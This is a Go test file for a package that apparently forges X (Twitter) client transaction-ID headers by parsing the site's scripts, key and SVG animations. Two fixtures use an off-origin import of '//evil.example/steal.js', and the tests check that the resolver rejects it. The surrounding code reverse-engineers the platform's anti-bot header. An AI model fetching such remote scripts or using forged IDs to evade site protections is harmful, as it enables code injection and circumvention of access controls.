package xid

import (
	"encoding/base64"
	"fmt"
	"strings"
	"testing"
)

func TestOnDemandURLReadsWebpackHash(t *testing.T) {
	page := `59924:"ondemand.s",60041:"i18n/emoji",59924:"4b0d8ef8e73c2f3d"`
	got := OnDemandURL(page)
	want := "https://abs.twimg.com/responsive-web/client-web/ondemand.s.4b0d8ef8e73c2f3da.js"
	if got != want {
		t.Fatalf("got %s", got)
	}
}

func TestResolveScriptFollowsXWebModuleGraphAndRejectsOffOrigin(t *testing.T) {
	page := `<html><head><script>!function(){var entryHref="https://abs.twimg.com/x-web/x-web/entry-client-Cs582e4t.js";}()</script></head></html>`
	entry := `import{a}from"./assets/other.js";import{b}from"./assets/Dl5LCJnr.js";`
	runtime := strings.Repeat("/*padding*/", 40) +
		"function Qs(){return import(`//evil.example/steal.js`),import(`./CvpApK-o.js`)}" +
		"function Pve(t){let i=new Headers();i.set(`x-client-transaction-id`,r)}"
	botox := `function k(w){return parseInt(w[2], 16)+parseInt(w[3], 16)+parseInt(w[4], 16)+parseInt(w[5], 16)}`

	files := map[string]string{
		"https://abs.twimg.com/x-web/x-web/entry-client-Cs582e4t.js": entry,
		"https://abs.twimg.com/x-web/x-web/assets/other.js":          `export const a = 1;`,
		"https://abs.twimg.com/x-web/x-web/assets/Dl5LCJnr.js":       runtime,
		"https://abs.twimg.com/x-web/x-web/assets/CvpApK-o.js":       botox,
	}
	got, err := ResolveScript(page, func(u string) (string, error) {
		if strings.Contains(u, "evil.example") {
			t.Fatalf("attempted off-origin fetch: %s", u)
		}
		body, ok := files[u]
		if !ok {
			return "", fmt.Errorf("404 %s", u)
		}
		return body, nil
	})
	if err != nil {
		t.Fatalf("ResolveScript error: %v", err)
	}
	if got != botox {
		t.Fatalf("got %q, want %q", got, botox)
	}
}

func TestNewIgnoresNonSVGLoadingAnimWrappers(t *testing.T) {
	rawKey := make([]byte, 48)
	for i := range rawKey {
		rawKey[i] = byte(i + 1)
	}
	rawKey[5] = 4
	// rawKey[5]%4 == 4%4 == 0, rawKey[2]%16 == 3%16 == 3 -> frame 0 (fails if <style> wrapper is not filtered), row 3
	keyB64 := base64.StdEncoding.EncodeToString(rawKey)
	row := "C10 20 30 40 50 60 70 80 90 100 110"
	d := "M0 0 0 00" + strings.Repeat(row, 5)
	var svgs strings.Builder
	for i := 0; i < 4; i++ {
		fmt.Fprintf(&svgs, `<svg id="loading-x-anim-%d"><g><path d="M0 0"/><path d="%s"/></g></svg>`, i, d)
	}
	page := `<html><head><meta name="twitter-site-verification" content="` + keyB64 + `">` +
		`<style id="loading-x-anim-css">.x{}</style></head>` +
		`<body><div id="loading-x-anim-svgs">` + svgs.String() + `</div></body></html>`
	ondemand := `parseInt(a[2], 16);parseInt(a[3], 16);parseInt(a[4], 16);parseInt(a[5], 16);`

	gen, err := New(page, ondemand)
	if err != nil {
		t.Fatalf("New failed with x-web loading-x-anim wrappers: %v", err)
	}
	if id := gen.ID("GET", "/i/api/graphql/wx8Axy-IrFCQnwCuW2NuRA/UserRepliesTimeline"); len(id) < 60 {
		t.Fatalf("unexpected transaction ID %q", id)
	}
}

func TestNewRejectsOutOfRangeRowIndexWithoutPanic(t *testing.T) {
	rawKey := make([]byte, 12)
	for i := range rawKey {
		rawKey[i] = byte(i + 1)
	}
	keyB64 := base64.StdEncoding.EncodeToString(rawKey)
	row := "C10 20 30 40 50 60 70 80 90 100 110"
	d := "M0 0 0 00" + strings.Repeat(row, 4)
	page := `<html><head><meta name="twitter-site-verification" content="` + keyB64 + `"></head>` +
		`<body><svg id="loading-x-anim-0"><g><path d="M0 0"/><path d="` + d + `"/></g></svg></body></html>`
	ondemand := `parseInt(a[64], 16);parseInt(a[2], 16);`
	if _, err := New(page, ondemand); err == nil {
		t.Fatal("expected out-of-range rowIndex error")
	}
}

func TestResolveTwimgURLRejectsOffOriginPortsAndUserinfo(t *testing.T) {
	base := "https://abs.twimg.com/x-web/x-web/assets/Dl5LCJnr.js"
	for _, bad := range []string{
		"//evil.example/a.js",
		"http://abs.twimg.com/x-web/a.js",
		"https://user@abs.twimg.com/x-web/a.js",
		"https://abs.twimg.com:8443/x-web/a.js",
	} {
		if got := resolveTwimgURL(base, bad); got != "" {
			t.Fatalf("resolveTwimgURL(%q) = %q, want empty", bad, got)
		}
	}
	want := "https://abs.twimg.com/x-web/x-web/assets/CvpApK-o.js"
	if got := resolveTwimgURL(base, "./CvpApK-o.js"); got != want {
		t.Fatalf("got %q, want %q", got, want)
	}
}

func TestOnDemandURLReadsLegacyAssignment(t *testing.T) {
	page := `"ondemand.s":"abcdef1234567890"`
	got := OnDemandURL(page)
	want := "https://abs.twimg.com/responsive-web/client-web/ondemand.s.abcdef1234567890a.js"
	if got != want {
		t.Fatalf("got %s", got)
	}
}
